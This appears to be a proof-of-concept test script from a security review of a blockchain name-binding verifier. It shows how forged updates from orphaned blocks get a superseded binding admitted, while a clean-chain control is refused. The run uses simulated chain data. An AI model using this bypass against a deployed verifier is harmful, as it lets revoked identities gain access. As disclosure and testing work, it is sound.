"""PoC 5: Missing active-chain blocks[block_hash] validation on name-update spines (B_1, 0x10, 0x0c target,
0x13 B_2, emancipation) inside verify_origin_and_status().

Demonstrates end-to-end through admit_and_reserve (with strict Draft 2020-12 ChainView + wire schemas):
  - Orphaned-block 0x10 cancel on B_2 (block_hash absent from chain.blocks!) cancels a matured 0x13 rebind
    and causes admit_and_reserve to ADMIT SUPERSEDED B_1!
  - Orphaned-block NAME_FIRSTUPDATE on B_1 or 0x0c recovery target B_2 is accepted by verify_origin_and_status()
    instead of failing closed ORIGIN_STATUS_INCOMPLETE!
"""
from __future__ import annotations

import sys
from pathlib import Path
_HERE = str(Path(__file__).resolve().parent)
if _HERE not in sys.path:
    sys.path.insert(0, _HERE)

import copy
from _harness_s2 import (
    DER_SIG_ALL,
    GENESIS_MAIN,
    add_confirmed_tx,
    add_name_lineage,
    append_name_update,
    assert_chainview_schema_valid,
    bh,
    build_autonomous_origin_env,
    h32,
    kp,
    sl,
    spend_input_for_policy,
    sv,
)


def main():
    tip_h = 749000
    env = build_autonomous_origin_env(
        tag="p5",
        tip_h=tip_h,
        min_h=748000,
        h_origin=748100,
        h_fu=748110,
        h_bind=748120,
        recovery_delay=144,
        with_recovery=True,
        with_ward=False,
    )
    cv = env["cv"]
    oid = env["oid"]
    v = env["v"]

    # Set up host + manifest for B_1 so we can call admit_and_reserve on superseded B_1
    k_host_o, k_host_r = kp("p5-host-o"), kp("p5-host-r")
    host_reg_tx = h32("p5-host-reg")
    add_name_lineage(cv, "id/p5-host", host_reg_tx, k_host_o["owner_pol"], {}, first_h=748050)
    host_pin = {"name": "id/p5-host", "owner_policy": k_host_o["owner_pol"], "registration": {"txid": host_reg_tx, "vout": 0}}
    b1_man = {
        "type": "seallink-manifest/1", "network": "main", "owner": "id/p5-b1", "seq": 1,
        "providers": [{"label": "work", "provider": host_pin, "service_type": "mail"}],
    }
    b1_man_h = sl.content_addr(b1_man)

    # Complete legitimate 0x13 B_1 -> B_2 (matured at 748354, activated at 748360 -> B_1 is SUPERSEDED!)
    k_b2 = kp("p5-b2")
    b2_reg_tx = h32("p5-b2-reg")
    b2_rec = add_name_lineage(cv, "id/p5-b2", b2_reg_tx, k_b2["owner_pol"], {}, first_h=748150)

    offer_tx = h32("p5-offer")
    prev_b2_u = b2_rec["updates"][-1]
    u_off = append_name_update(cv, b2_rec, "id/p5-b2", offer_tx, 748200, k_b2["owner_pol"], {})
    add_confirmed_tx(
        cv, offer_tx, 748200,
        {"0": {"script_pubkey_hex": u_off["output_script_hex"], "value_sat": 1000000}, "1": {"script_pubkey_hex": k_b2["spk_hex"], "value_sat": 546}},
        inputs=[{"prev_txid": prev_b2_u["txid"], "prev_vout": 0, "script_sig_hex": "", "witness": [DER_SIG_ALL, k_b2["cpk"]], "prevout_script_pubkey_hex": prev_b2_u["output_script_hex"]}],
        version=0x7100,
    )

    b2_obj = {
        "type": "seallink-name-binding/1", "network": "main", "genesis": GENESIS_MAIN,
        "origin_id": oid, "seq": 2, "binding_mode": "voluntary",
        "name": "id/p5-b2", "registration": {"txid": b2_reg_tx, "vout": 0}, "owner_policy": k_b2["owner_pol"],
        "supersedes_binding_id": env["b1_id"], "consent_outpoint": {"txid": offer_tx, "vout": 1}, "delay_blocks": 144,
    }
    b2_id = sl.object_id(b2_obj)
    opret_13 = sl.encode_opreturn(0x13, b2_id, b2_reg_txid_hex=b2_reg_tx, b2_reg_vout=0, delay_blocks=144).hex()
    tx13_id = h32("p5-tx13")
    prev_b1_u = cv["names"]["id/p5-b1"]["updates"][-1]
    u13 = append_name_update(cv, cv["names"]["id/p5-b1"], "id/p5-b1", tx13_id, 748210, env["k_b1"]["owner_pol"], {}, opreturn_hex=opret_13)
    cv["txs"][offer_tx]["outputs"]["1"]["spent_by_txid"] = tx13_id
    add_confirmed_tx(
        cv, tx13_id, 748210,
        {"0": {"script_pubkey_hex": u13["output_script_hex"], "value_sat": 1000000}},
        inputs=[
            {"prev_txid": prev_b1_u["txid"], "prev_vout": 0, "script_sig_hex": "", "witness": [DER_SIG_ALL, env["k_b1"]["cpk"]], "prevout_script_pubkey_hex": prev_b1_u["output_script_hex"]},
            {"prev_txid": offer_tx, "prev_vout": 1, "script_sig_hex": "", "witness": [DER_SIG_ALL, k_b2["cpk"]], "prevout_script_pubkey_hex": k_b2["spk_hex"]},
        ],
        opreturn_hex=opret_13,
        version=0x7100,
    )
    # Later B_1 publishes link.grant + manifest (still superseded on active chain!)
    append_name_update(
        cv, cv["names"]["id/p5-b1"], "id/p5-b1", h32("p5-b1-post"), 748400,
        env["k_b1"]["owner_pol"], {"link": {"origin": oid, "grant": env["k_b1_grant"]["xpk"]}, "m": {"h": b1_man_h, "s": 1}},
    )
    # B_2 Step-3 activates at 748360
    append_name_update(cv, b2_rec, "id/p5-b2", h32("p5-b2-s3"), 748360, k_b2["owner_pol"], {"link": {"origin": oid}})

    # Build a valid grant & invocation issued by SUPERSEDED B_1
    k_rcpt, k_seal = kp("p5-rcpt"), kp("p5-gseal")
    g_fund_tx, g_seal_tx, g_iss_tx = h32("p5-g-fund"), h32("p5-g-seal"), h32("p5-g-iss")
    b1_pin = {"name": "id/p5-b1", "owner_policy": env["k_b1"]["owner_pol"], "registration": {"txid": env["b1_reg_tx"], "vout": 0}, "role_policy": env["k_b1_grant"]["role_pol"]}
    g_payload = {
        "type": "seallink-grant/1", "network": "main", "genesis": GENESIS_MAIN,
        "issuer": b1_pin, "recipient": {"mode": "key", "key": k_rcpt["xpk"]},
        "executor": {"name": "id/p5-host", "key": k_host_r["xpk"]},
        "recent_block": bh(748990), "not_before_height": 748990, "not_after_height": 755000,
        "revocation": {"mode": "seal", "kind": "revocable", "construction": "W", "seal": {"txid": g_seal_tx, "vout": 0, "script_policy": k_seal["owner_pol"]}},
        "capabilities": [{"action": "mail/read", "target": "mailbox:id/p5-b1:work", "where": {"folder": {"eq": "Inbox"}}}],
    }
    g_env = sl.sign_envelope(g_payload, [env["k_b1_grant"]["sk"]])
    gid = sl.object_id(g_payload)
    iss_dig = sl.signing_digest({"type": "seallink-issuance/1", "genesis": GENESIS_MAIN, "grant_id": gid, "grant_content_addr": sl.content_addr(g_env)}).hex()
    add_confirmed_tx(cv, g_fund_tx, 748980, {"0": {"script_pubkey_hex": env["k_b1"]["spk_hex"], "value_sat": 10000, "spent_by_txid": g_seal_tx}})
    add_confirmed_tx(
        cv, g_seal_tx, 748991,
        {"0": {"script_pubkey_hex": k_seal["spk_hex"], "value_sat": 546}, "1": {"script_pubkey_hex": env["k_b1"]["spk_hex"], "value_sat": 546, "spent_by_txid": g_iss_tx}},
        inputs=[{"prev_txid": g_fund_tx, "prev_vout": 0, "script_sig_hex": "", "witness": [DER_SIG_ALL, env["k_b1"]["cpk"]], "prevout_script_pubkey_hex": env["k_b1"]["spk_hex"]}],
    )
    add_confirmed_tx(
        cv, g_iss_tx, 748992, {},
        inputs=[{"prev_txid": g_seal_tx, "prev_vout": 1, "script_sig_hex": "", "witness": [DER_SIG_ALL, env["k_b1"]["cpk"]], "prevout_script_pubkey_hex": env["k_b1"]["spk_hex"]}],
        opreturn_hex=sl.encode_opreturn(0x01, iss_dig).hex(),
    )
    inv_env = sl.sign_envelope({
        "type": "seallink-invocation/1", "network": "main", "genesis": GENESIS_MAIN,
        "action": "mail/read", "target": "mailbox:id/p5-b1:work", "arguments": {"folder": "Inbox", "message_id": "m1"},
        "executor": {"name": "id/p5-host", "key": k_host_r["xpk"]},
        "iat": cv["now"], "exp": cv["now"] + 300, "nonce": h32("p5-nonce"),
        "proof_path": [{"grant_id": gid, "issuance_txid": g_iss_tx}],
    }, [k_rcpt["sk"]])
    ecfg = {
        "name": "id/p5-host", "key": k_host_r["xpk"], "pin": host_pin, "actions": ["mail/read"],
        "mailbox_bindings": {"mailbox:id/p5-b1:work": {"name": "id/p5-b1", "owner_policy": env["k_b1"]["owner_pol"], "registration": {"txid": env["b1_reg_tx"], "vout": 0}}},
    }
    ob = copy.deepcopy(env["ob"])
    ob["voluntary_rebind_bindings"] = [b2_obj]
    bundle = {"grants": [g_env], "manifests": {b1_man_h: b1_man}, "origin_bundle": ob}

    # --- NEGATIVE CONTROL 1: Clean chain -> superseded B_1 is REFUSED ORIGIN_BINDING_INVALID by admit_and_reserve! ---
    assert_chainview_schema_valid(cv)
    j1 = sv.FencedJournal(h32("p5-j1"), chain_scope=("main", GENESIS_MAIN))
    res_neg = v.admit_and_reserve(inv_env, bundle, sv.ChainView(cv), j1, ecfg, actual_message_meta={"folder": "Inbox"})
    assert res_neg.verdict == "REFUSE" and res_neg.refusal_code == "ORIGIN_BINDING_INVALID", f"Neg1 failed: {res_neg}"
    print(f"[NEGATIVE CONTROL 1 PASS] Clean chain refuses superseded B_1 in admit_and_reserve: {res_neg.refusal_code}")

    # --- POSITIVE EXPLOIT 1: Orphaned-block 0x10 cancel on B_2 (block_hash NOT in chain.blocks!) -> admit_and_reserve ADMITS superseded B_1! ---
    cv_exp1 = copy.deepcopy(cv)
    orphan_bh = h32("orphaned-fork-block-748250")
    assert orphan_bh not in cv_exp1["blocks"]
    opret_10 = sl.encode_opreturn(0x10, b2_id).hex()
    # Replace B_2's post-offer history with an orphaned-block 0x10 cancel at 748250
    b2_exp_rec = cv_exp1["names"]["id/p5-b2"]
    b2_exp_rec["updates"] = b2_exp_rec["updates"][:2]  # keep fu + offer
    append_name_update(
        cv_exp1, b2_exp_rec, "id/p5-b2", h32("p5-b2-orphan-0x10"), 748250,
        k_b2["owner_pol"], {}, opreturn_hex=opret_10, block_hash_override=orphan_bh,
    )
    assert_chainview_schema_valid(cv_exp1)
    # Negative sub-check: resolve_name on id/p5-b2 DOES reject the orphaned block_hash!
    assert v.resolve_name("id/p5-b2", sv.ChainView(cv_exp1)) == (None, "NAME_HISTORY_UNAVAILABLE")
    # Exploit: admit_and_reserve on superseded B_1 NEVER validates blocks[bh] on B_2's updates, accepts orphaned 0x10, and ADMITS superseded B_1!
    j2 = sv.FencedJournal(h32("p5-j2"), chain_scope=("main", GENESIS_MAIN))
    res_exp1 = v.admit_and_reserve(inv_env, bundle, sv.ChainView(cv_exp1), j2, ecfg, actual_message_meta={"folder": "Inbox"})
    assert res_exp1.verdict == "ADMIT", f"Expected exploit ADMIT, got {res_exp1}"
    print(f"[POSITIVE EXPLOIT 1 CONFIRMED] Orphaned-block 0x10 on B_2 (missing blocks[bh]) cancels 0x13 and causes admit_and_reserve to ADMIT SUPERSEDED B_1: verdict={res_exp1.verdict}")

    # --- POSITIVE EXPLOIT 2: Orphaned-block NAME_FIRSTUPDATE on B_1 accepted by verify_origin_and_status! ---
    cv_exp2 = copy.deepcopy(cv)
    cv_exp2["names"]["id/p5-b1"]["updates"][0]["block_hash"] = h32("orphaned-b1-fu-block")
    assert_chainview_schema_valid(cv_exp2)
    assert v.resolve_name("id/p5-b1", sv.ChainView(cv_exp2), allow_unresolved_voluntary_rebind=True) == (None, "NAME_HISTORY_UNAVAILABLE")
    st_exp2, err_exp2 = v.verify_origin_and_status(ob, sv.ChainView(cv_exp2))
    assert err_exp2 is None and st_exp2 is not None, f"Expected exploit accept, got {(st_exp2, err_exp2)}"
    print(f"[POSITIVE EXPLOIT 2 CONFIRMED] Orphaned-block B_1 NAME_FIRSTUPDATE (missing blocks[bh]) ACCEPTED by verify_origin_and_status: active={st_exp2['binding']['name']}")
    print("ALL POC_05 ASSERTIONS PASSED")


if __name__ == "__main__":
    main()
